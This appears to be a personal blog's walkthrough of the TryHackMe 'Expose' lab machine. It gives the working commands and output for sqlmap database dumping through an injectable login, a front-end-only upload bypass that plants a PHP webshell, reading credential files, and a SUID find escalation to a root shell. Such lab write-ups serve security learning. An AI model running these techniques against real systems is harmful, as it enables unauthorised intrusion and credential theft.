---
title: "TryHackMe Expose Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-07-19 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Expose,Walkthrough,Linux]
image :
    path : /assets/img/expose/banner.png
---

- Expose is a Linux Easy level machine on TryHackMe . we abuse a SQL injection on a hidden admin login to leak credentials and some secret endpoints , bypass a weak file upload to land a shell , grab SSH creds dropped on the box , and finish with a classic SUID find for root .

| Name       | Expose    |
| ---------- | --------- |
| Level      | Easy      |
| Technology | Linux     |
| Platform   | Tryhackme |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- starting with the full nmap scan .

```bash
nmap -sC -sV -p- 10.201.10.245 --min-rate=4000 -oN result.txt
```

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd (anonymous allowed)
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu
53/tcp   open  domain      ISC BIND 9.16.1
1337/tcp open  http        Apache httpd 2.4.41 ((Ubuntu))  EXPOSED
1883/tcp open  mosquitto   version 1.6.9
```

- anonymous FTP gave me nothing , so the interesting stuff is the web app on port 1337 titled `EXPOSED` . i started fuzzing directories with gobuster .

```bash
gobuster dir -u http://10.201.10.245:1337/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

- alongside the usual `/admin` and `/phpmyadmin` i found a custom directory , `/admin_101` , which gave me a proper admin login page .

```
/admin        (Status: 301)
/phpmyadmin   (Status: 301)
/admin_101
```

![](/assets/img/expose/20250901230837.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- i captured the login request and threw it at sqlmap . the `email` parameter was injectable , so i dumped the database .

```bash
sqlmap -r admin_login.txt --level 5 --risk 3 --dump
```

- the `user` table gave me a set of credentials , and more importantly the `config` table leaked two secret endpoints .

```
Database: expose
Table: user
| email           | password                            |
| hacker@root.thm | VeryDifficultPassword!!#@#@!#!@#1231 |

Table: config
| url                          | note                                                |
| /file1010111/index.php       | 69c66901194a6486176e81f5945b8929                    |
| /upload-cv00101011/index.php | // ONLY ACCESSIBLE THROUGH USERNAME STARTING WITH Z |
```

- that config hint is gold . there is an upload page at `/upload-cv00101011/` that is only meant to be reached by a username starting with `Z` , and a protected file area at `/file1010111/` . i worked through those pages and also pulled `/etc/passwd` which showed a real user matching that hint .

```
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
zeamkish:x:1001:1001:Zeam Kish,1,1,:/home/zeamkish:/bin/bash
```

![](/assets/img/expose/20250901232701.png)

- the upload page only had front end validation , so i uploaded a PNG to pass the check and then swapped it for a PHP webshell on the request . once uploaded , the shell landed under `/upload_thm_1001` .

![](/assets/img/expose/20250901233056.png)

![](/assets/img/expose/20250901233437.png)

- hitting the shell gave me code execution as `www-data` . poking around `/home/zeamkish` there was a `flag.txt` i could not read and an `ssh_creds.txt` i could .

```
www-data@ip-10-201-89-136:/home/zeamkish$ cat ssh_creds.txt
SSH CREDS
zeamkish
easytohack@123
```

- with those creds i SSH'd in as zeamkish and read the user flag .

```bash
ssh zeamkish@10.201.89.136
```

```bash
zeamkish@ip-10-201-89-136:~$ cat flag.txt
THM{USER_FLAG_<redacted>}
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- for root i ran linpeas and looked for SUID binaries and sudo rights . `find` was available to abuse , and it is a textbook GTFOBins SUID escalation .

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
```

- that `-p` keeps the privileges , dropping me straight into a root shell .

```bash
# whoami
root
# cat /root/flag.txt
THM{ROOT_EXPOSED_<redacted>}
```

- and that finishes Expose . a fun box that rewards full directory enumeration ( those weirdly named endpoints ) , SQLi to leak both creds and secret paths , a trivial upload bypass , and a SUID find for the final step .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
